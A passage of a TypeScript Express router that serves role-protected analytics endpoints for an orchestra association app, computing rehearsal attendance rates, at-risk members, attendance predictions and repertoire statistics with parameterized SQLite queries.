      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        ELSE 0 END as avg_attendance_rate
    FROM rehearsal_attendance a
    JOIN rehearsals r ON a.rehearsal_id = r.id
    WHERE r.association_id = ? AND r.date >= date('now', '-6 months') AND r.date <= date('now')${orchestraFilter}
  `,
      )
      .get(...params) as any;

    // Current month rate
    const currentMonthStats = db
      .prepare(
        `
    SELECT
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        END as rate
    FROM rehearsal_attendance a
    JOIN rehearsals r ON a.rehearsal_id = r.id
    WHERE r.association_id = ? AND r.date >= date('now', 'start of month') AND r.date <= date('now')${orchestraFilter}
  `,
      )
      .get(...params) as any;

    // Previous month rate
    const previousMonthParams = [...params];
    const previousMonthStats = db
      .prepare(
        `
    SELECT
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        END as rate
    FROM rehearsal_attendance a
    JOIN rehearsals r ON a.rehearsal_id = r.id
    WHERE r.association_id = ?
      AND r.date >= date('now', 'start of month', '-1 month')
      AND r.date < date('now', 'start of month')${orchestraFilter}
  `,
      )
      .get(...previousMonthParams) as any;

    const overview: AttendanceOverview = {
      avgAttendanceRate: Math.round((overallStats.avg_attendance_rate || 0) * 10) / 10,
      totalMembers: overallStats.total_members || 0,
      totalRehearsals: overallStats.total_rehearsals || 0,
      acceptedCount: overallStats.accepted_count || 0,
      declinedCount: overallStats.declined_count || 0,
      currentMonthRate: Math.round((currentMonthStats?.rate || 0) * 10) / 10,
      previousMonthRate: Math.round((previousMonthStats?.rate || 0) * 10) / 10,
      // Een maand zonder reacties is geen 0%: dan valt er niets te vergelijken.
      trend:
        currentMonthStats?.rate == null || previousMonthStats?.rate == null
          ? 0
          : Math.round((currentMonthStats.rate - previousMonthStats.rate) * 10) / 10,
    };

    res.json(overview);
  }),
);

/**
 * @swagger
 * /analytics/attendance/trends:
 *   get:
 *     summary: Get attendance trends over time
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: months
 *         schema:
 *           type: integer
 *           default: 12
 *         description: Number of months to include
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Monthly attendance trends
 */
router.get(
  '/attendance/trends',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { months = '12', orchestraId } = req.query;
    const associationId = req.user!.associationId!;
    const monthsNum = parseInt(months as string) || 12;

    let orchestraFilter = '';
    const params: unknown[] = [associationId, monthsNum];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }

    const trends = db
      .prepare(
        `
    SELECT
      strftime('%Y-%m', r.date) as month,
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        ELSE 0 END as attendance_rate,
      COUNT(DISTINCT CASE WHEN a.status = 'accepted' THEN a.user_id END) as unique_attendees,
      COUNT(DISTINCT r.id) as total_rehearsals
    FROM rehearsals r
    LEFT JOIN rehearsal_attendance a ON r.id = a.rehearsal_id
    WHERE r.association_id = ? AND r.date >= date('now', '-' || ? || ' months') AND r.date <= date('now')${orchestraFilter}
    GROUP BY strftime('%Y-%m', r.date)
    ORDER BY month
  `,
      )
      .all(...params) as any[];

    const result: AttendanceTrend[] = trends.map((t) => ({
      month: t.month,
      attendanceRate: Math.round((t.attendance_rate || 0) * 10) / 10,
      uniqueAttendees: t.unique_attendees || 0,
      totalRehearsals: t.total_rehearsals || 0,
    }));

    res.json(result);
  }),
);

/**
 * @swagger
 * /analytics/attendance/by-section:
 *   get:
 *     summary: Get attendance breakdown by instrument section
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Attendance by instrument section
 */
router.get(
  '/attendance/by-section',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { orchestraId } = req.query;
    const associationId = req.user!.associationId!;

    let orchestraFilter = '';
    const params: unknown[] = [associationId];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }

    const sections = db
      .prepare(
        `
    SELECT
      i.name as instrument,
      i.id as instrument_id,
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        ELSE 0 END as attendance_rate,
      COUNT(DISTINCT a.user_id) as member_count,
      COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) as total_responses
    FROM rehearsal_attendance a
    JOIN users u ON a.user_id = u.id
    JOIN user_instruments ui ON u.id = ui.user_id
    JOIN instruments i ON ui.instrument_id = i.id
    JOIN rehearsals r ON a.rehearsal_id = r.id
    WHERE r.association_id = ? AND r.date >= date('now', '-6 months') AND r.date <= date('now')${orchestraFilter}
    GROUP BY i.id
    HAVING total_responses > 0
    ORDER BY attendance_rate ASC
  `,
      )
      .all(...params) as any[];

    const result: SectionAttendance[] = sections.map((s) => ({
      instrumentId: s.instrument_id,
      instrument: s.instrument,
      attendanceRate: Math.round((s.attendance_rate || 0) * 10) / 10,
      memberCount: s.member_count || 0,
      totalResponses: s.total_responses || 0,
    }));

    res.json(result);
  }),
);

/**
 * @swagger
 * /analytics/attendance/by-member:
 *   get:
 *     summary: Get individual member attendance statistics
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 50
 *         description: Number of members to return
 *       - in: query
 *         name: sortBy
 *         schema:
 *           type: string
 *           enum: [rate_asc, rate_desc, name]
 *           default: rate_desc
 *         description: Sort order
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Member attendance statistics
 */
router.get(
  '/attendance/by-member',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { limit = '50', sortBy = 'rate_desc', orchestraId } = req.query;
    const associationId = req.user!.associationId!;
    const limitNum = Math.min(parseInt(limit as string) || 50, 200);

    let orchestraFilter = '';
    const params: unknown[] = [associationId];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }

    // Determine sort order
    let orderClause = 'ORDER BY attendance_rate DESC';
    if (sortBy === 'rate_asc') orderClause = 'ORDER BY attendance_rate ASC';
    else if (sortBy === 'name') orderClause = 'ORDER BY u.last_name, u.first_name';

    params.push(limitNum);

    const members = db
      .prepare(
        `
    SELECT
      u.id,
      u.first_name,
      u.last_name,
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        ELSE 0 END as attendance_rate,
      COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) as present_count,
      COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) as total_count,
      (SELECT i.name FROM user_instruments ui2 JOIN instruments i ON ui2.instrument_id = i.id WHERE ui2.user_id = u.id LIMIT 1) as instrument
    FROM users u
    JOIN rehearsal_attendance a ON u.id = a.user_id
    JOIN rehearsals r ON a.rehearsal_id = r.id
    WHERE r.association_id = ? AND r.date >= date('now', '-6 months') AND r.date <= date('now') AND u.status = 'active'${orchestraFilter}
    GROUP BY u.id
    HAVING total_count > 0
    ${orderClause}
    LIMIT ?
  `,
      )
      .all(...params) as any[];

    const result: MemberAttendanceStats[] = members.map((m) => ({
      id: m.id,
      firstName: m.first_name,
      lastName: m.last_name,
      attendanceRate: Math.round((m.attendance_rate || 0) * 10) / 10,
      presentCount: m.present_count || 0,
      totalCount: m.total_count || 0,
      instrument: m.instrument,
    }));

    res.json(result);
  }),
);

/**
 * @swagger
 * /analytics/attendance/at-risk:
 *   get:
 *     summary: Get members with declining attendance
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: At-risk members list
 */
router.get(
  '/attendance/at-risk',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { orchestraId } = req.query;
    const associationId = req.user!.associationId!;

    let orchestraFilter = '';
    const params: unknown[] = [associationId];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }

    // Get members with declining attendance (recent 2 months vs previous 4 months)
    const atRisk = db
      .prepare(
        `
    WITH recent AS (
      SELECT
        a.user_id,
        CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
          THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
          ELSE NULL END as recent_rate
      FROM rehearsal_attendance a
      JOIN rehearsals r ON a.rehearsal_id = r.id
      WHERE r.association_id = ? AND r.date >= date('now', '-2 months') AND r.date <= date('now')${orchestraFilter}
      GROUP BY a.user_id
    ),
    previous AS (
      SELECT
        a.user_id,
        CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
          THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
          ELSE NULL END as previous_rate
      FROM rehearsal_attendance a
      JOIN rehearsals r ON a.rehearsal_id = r.id
      WHERE r.association_id = ? AND r.date >= date('now', '-6 months') AND r.date < date('now', '-2 months')${orchestraFilter}
      GROUP BY a.user_id
    )
    SELECT
      u.id,
      u.first_name,
      u.last_name,
      COALESCE(recent.recent_rate, 0) as recent_rate,
      COALESCE(previous.previous_rate, 0) as previous_rate,
      (COALESCE(recent.recent_rate, 0) - COALESCE(previous.previous_rate, 0)) as trend
    FROM users u
    JOIN recent ON u.id = recent.user_id
    LEFT JOIN previous ON u.id = previous.user_id
    WHERE u.status = 'active'
      AND (
        (recent.recent_rate IS NOT NULL AND previous.previous_rate IS NOT NULL AND recent.recent_rate < previous.previous_rate - 10)
        OR recent.recent_rate < 50
      )
    ORDER BY trend ASC, recent_rate ASC
    LIMIT 20
  `,
      )
      .all(associationId, ...params.slice(1), associationId, ...params.slice(1)) as any[];

    const result: AtRiskMember[] = atRisk.map((m) => {
      let riskLevel: 'high' | 'medium' | 'low' = 'low';
      if (m.recent_rate < 30 || m.trend < -30) riskLevel = 'high';
      else if (m.recent_rate < 50 || m.trend < -15) riskLevel = 'medium';

      return {
        id: m.id,
        firstName: m.first_name,
        lastName: m.last_name,
        recentRate: Math.round((m.recent_rate || 0) * 10) / 10,
        previousRate: Math.round((m.previous_rate || 0) * 10) / 10,
        trend: Math.round((m.trend || 0) * 10) / 10,
        riskLevel,
      };
    });

    res.json(result);
  }),
);

/**
 * @swagger
 * /analytics/attendance/predictions:
 *   get:
 *     summary: Get predicted attendance for upcoming rehearsals
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 5
 *         description: Number of upcoming rehearsals to predict
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Attendance predictions for upcoming rehearsals
 */
router.get(
  '/attendance/predictions',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { limit = '5', orchestraId } = req.query;
    const associationId = req.user!.associationId!;
    const limitNum = Math.min(parseInt(limit as string) || 5, 10);

    let orchestraFilter = '';
    const params: unknown[] = [associationId];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }
    params.push(limitNum);

    // Get upcoming rehearsals
    const upcomingRehearsals = db
      .prepare(
        `
    SELECT id, date, orchestra_id,
           CAST(strftime('%w', date) AS INTEGER) as day_of_week
    FROM rehearsals r
    WHERE r.association_id = ? AND r.date >= date('now')${orchestraFilter}
    ORDER BY date
    LIMIT ?
  `,
      )
      .all(...params) as any[];

    // Get historical attendance rate by day of week
    const dayRates = db
      .prepare(
        `
    SELECT
      CAST(strftime('%w', r.date) AS INTEGER) as day_of_week,
      -- Per sectie is dit al één groep, dus de opkomst is hier meteen het
      -- gemiddelde. Een AVG() eromheen zou een aggregaat in een aggregaat
      -- zijn, en dat weigert SQLite.
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        ELSE 0 END as avg_rate
    FROM rehearsals r
    LEFT JOIN rehearsal_attendance a ON r.id = a.rehearsal_id
    WHERE r.association_id = ? AND r.date >= date('now', '-6 months') AND r.date < date('now')${orchestraFilter}
    GROUP BY strftime('%w', r.date)
  `,
      )
      .all(associationId, ...(orchestraId ? [orchestraId] : [])) as any[];

    const dayRateMap = new Map(dayRates.map((d) => [d.day_of_week, d.avg_rate || 70]));

    // Get total active members count
    const memberCount = db
      .prepare(
        `
    SELECT COUNT(*) as count FROM users WHERE association_id = ? AND status = 'active'
  `,
      )
      .get(associationId) as { count: number };

    // Get section averages for understaffed detection
    const sectionAverages = db
      .prepare(
        `
    SELECT
      i.name as instrument,
      COUNT(DISTINCT u.id) as member_count,
      -- Zelfde reden als hierboven: een aggregaat in een aggregaat mag niet.
      --
      -- De grens van drie maanden hoort in de telling en niet in de
      -- ON-clausule van de LEFT JOIN. Daar gooit hij de aanwezigheidsrij
      -- namelijk niet weg maar maakt hij alleen de kolommen van de repetitie
      -- leeg, waarna de rij in COUNT() gewoon meetelt. Afmeldingen van jaren
      -- terug drukten zo het gemiddelde van vandaag. De LEFT JOIN zelf blijft
      -- staan: leden zonder aanwezigheid moeten in member_count meetellen.
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') AND r.date BETWEEN date('now', '-3 months') AND date('now') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' AND r.date BETWEEN date('now', '-3 months') AND date('now') THEN 1 END) * 100.0
             / COUNT(CASE WHEN a.status IN ('accepted', 'declined') AND r.date BETWEEN date('now', '-3 months') AND date('now') THEN 1 END)
        ELSE 0 END as avg_rate
    FROM users u
    JOIN user_instruments ui ON u.id = ui.user_id
    JOIN instruments i ON ui.instrument_id = i.id
    LEFT JOIN rehearsal_attendance a ON u.id = a.user_id
    LEFT JOIN rehearsals r ON a.rehearsal_id = r.id
    WHERE u.association_id = ? AND u.status = 'active'
    GROUP BY i.id
  `,
      )
      .all(associationId) as any[];

    const predictions: AttendancePrediction[] = upcomingRehearsals.map((rehearsal) => {
      const dayRate = dayRateMap.get(rehearsal.day_of_week) || 70;
      const predictedRate = Math.round(dayRate * 10) / 10;
      const predictedCount = Math.round((memberCount.count * predictedRate) / 100);

      // Find potentially understaffed sections
      const understaffedSections = sectionAverages
        .filter((s) => {
          const expected = Math.round((s.member_count * (s.avg_rate || 70)) / 100);
          return expected < 2 && s.member_count >= 2; // Section might be understaffed
        })
        .map((s) => ({
          instrument: s.instrument,
          expected: Math.round((s.member_count * (s.avg_rate || 70)) / 100),
          needed: 2, // Minimum needed
        }));

      return {
        rehearsalId: rehearsal.id,
        date: rehearsal.date,
        predictedCount,
        predictedRate,
        dayOfWeek: rehearsal.day_of_week,
        understaffedSections,
      };
    });

    res.json(predictions);
  }),
);

/**
 * @swagger
 * /analytics/attendance/by-day-of-week:
 *   get:
 *     summary: Get attendance heatmap by day of week
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Attendance by day of week
 */
router.get(
  '/attendance/by-day-of-week',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { orchestraId } = req.query;
    const associationId = req.user!.associationId!;

    let orchestraFilter = '';
    const params: unknown[] = [associationId];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }

    const dayStats = db
      .prepare(
        `
    SELECT
      CAST(strftime('%w', r.date) AS INTEGER) as day_of_week,
      COUNT(DISTINCT r.id) as rehearsal_count,
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        ELSE 0 END as attendance_rate
    FROM rehearsals r
    LEFT JOIN rehearsal_attendance a ON r.id = a.rehearsal_id
    WHERE r.association_id = ? AND r.date >= date('now', '-12 months') AND r.date <= date('now')${orchestraFilter}
    GROUP BY strftime('%w', r.date)
    ORDER BY day_of_week
  `,
      )
      .all(...params) as any[];

    const result = dayStats.map((d) => ({
      dayOfWeek: d.day_of_week,
      rehearsalCount: d.rehearsal_count || 0,
      attendanceRate: Math.round((d.attendance_rate || 0) * 10) / 10,
    }));

    res.json(result);
  }),
);

/**
 * @swagger
 * /analytics/attendance/leaderboard:
 *   get:
 *     summary: Get top members by attendance
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 10
 *         description: Number of members to return
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Top members by attendance
 */
router.get(
  '/attendance/leaderboard',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { limit = '10', orchestraId } = req.query;
    const associationId = req.user!.associationId!;
    const limitNum = Math.min(parseInt(limit as string) || 10, 50);

    let orchestraFilter = '';
    const params: unknown[] = [associationId];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }
    params.push(limitNum);

    const leaders = db
      .prepare(
        `
    SELECT
      u.id,
      u.first_name,
      u.last_name,
      CASE WHEN COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) > 0
        THEN COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) * 100.0 / COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END)
        ELSE 0 END as attendance_rate,
      COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) as present_count,
      COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) as total_count,
      (SELECT i.name FROM user_instruments ui2 JOIN instruments i ON ui2.instrument_id = i.id WHERE ui2.user_id = u.id LIMIT 1) as instrument
    FROM users u
    JOIN rehearsal_attendance a ON u.id = a.user_id
    JOIN rehearsals r ON a.rehearsal_id = r.id
    WHERE r.association_id = ? AND r.date >= date('now', '-6 months') AND r.date <= date('now') AND u.status = 'active'${orchestraFilter}
    GROUP BY u.id
    HAVING total_count >= 5
    ORDER BY attendance_rate DESC, present_count DESC
    LIMIT ?
  `,
      )
      .all(...params) as any[];

    const result = leaders.map((m, index) => ({
      rank: index + 1,
      id: m.id,
      firstName: m.first_name,
      lastName: m.last_name,
      attendanceRate: Math.round((m.attendance_rate || 0) * 10) / 10,
      presentCount: m.present_count || 0,
      totalCount: m.total_count || 0,
      instrument: m.instrument,
    }));

    res.json(result);
  }),
);

// =============================================================================
// REPERTOIRE ANALYTICS (Existing routes)
// =============================================================================

/**
 * @swagger
 * /analytics/repertoire/overview:
 *   get:
 *     summary: Get repertoire overview statistics
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Repertoire overview statistics
 */
router.get(
  '/repertoire/overview',
  authenticateToken,
  requireRole('music_committee', 'admin', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { orchestraId } = req.query;

    const overview = repertoireStats.getRepertoireOverview(req.user!.associationId!, orchestraId as string | undefined);

    res.json(overview);
  }),
);

/**
 * @swagger
 * /analytics/repertoire/most-played:
 *   get:
 *     summary: Get most played pieces
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 20
 *         description: Number of pieces to return
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: List of most played pieces
 */
router.get(
  '/repertoire/most-played',
  authenticateToken,
  requireRole('music_committee', 'admin', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { limit = '20', orchestraId } = req.query;

    const pieces = repertoireStats.getMostPlayedPieces(
      req.user!.associationId!,
      parseInt(limit as string) || 20,
      orchestraId as string | undefined,
    );

    res.json(pieces);
  }),
);

/**
 * @swagger
 * /analytics/repertoire/not-played:
 *   get:
 *     summary: Get pieces not played recently
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: months
 *         schema:
 *           type: integer
 *           default: 6
 *         description: Number of months threshold
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 50
 *         description: Number of pieces to return
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: List of pieces not played recently
 */
router.get(
  '/repertoire/not-played',
  authenticateToken,
  requireRole('music_committee', 'admin', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { months = '6', limit = '50', orchestraId } = req.query;

    const pieces = repertoireStats.getNotPlayedPieces(
      req.user!.associationId!,
      parseInt(months as string) || 6,
      parseInt(limit as string) || 50,
      orchestraId as string | undefined,
    );

    res.json(pieces);
  }),
);

/**
 * @swagger
 * /analytics/repertoire/by-genre:
 *   get:
 *     summary: Get repertoire statistics by genre
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Statistics grouped by genre
 */
router.get(
  '/repertoire/by-genre',
  authenticateToken,
  requireRole('music_committee', 'admin', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { orchestraId } = req.query;

    const stats = repertoireStats.getStatsByGenre(req.user!.associationId!, orchestraId as string | undefined);

    res.json(stats);
  }),
);

/**
 * @swagger
 * /analytics/repertoire/by-composer:
 *   get:
 *     summary: Get repertoire statistics by composer
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 30
 *         description: Number of composers to return
 *     responses:
 *       200:
 *         description: Statistics grouped by composer
 */
router.get(
  '/repertoire/by-composer',
  authenticateToken,
  requireRole('music_committee', 'admin', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { limit = '30' } = req.query;

    const stats = repertoireStats.getStatsByComposer(req.user!.associationId!, parseInt(limit as string) || 30);

    res.json(stats);
  }),
);

/**
 * @swagger
 * /analytics/repertoire/timeline:
 *   get:
 *     summary: Get performance history timeline
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: startDate
 *         schema:
 *           type: string
 *           format: date
 *         description: Start date for timeline (defaults to 2 years ago)
 *       - in: query
 *         name: endDate
 *         schema:
 *           type: string
 *           format: date
 *         description: End date for timeline (defaults to today)
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 100
 *         description: Maximum number of entries to return
 *     responses:
 *       200:
 *         description: Performance timeline entries
 */
router.get(
  '/repertoire/timeline',
  authenticateToken,
  requireRole('music_committee', 'admin', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { startDate, endDate, orchestraId, limit = '100' } = req.query;

    const timeline = repertoireStats.getPerformanceTimeline(
      req.user!.associationId!,
      startDate as string | undefined,
      endDate as string | undefined,
      orchestraId as string | undefined,
      parseInt(limit as string) || 100,
    );

    res.json(timeline);
  }),
);

export default router;
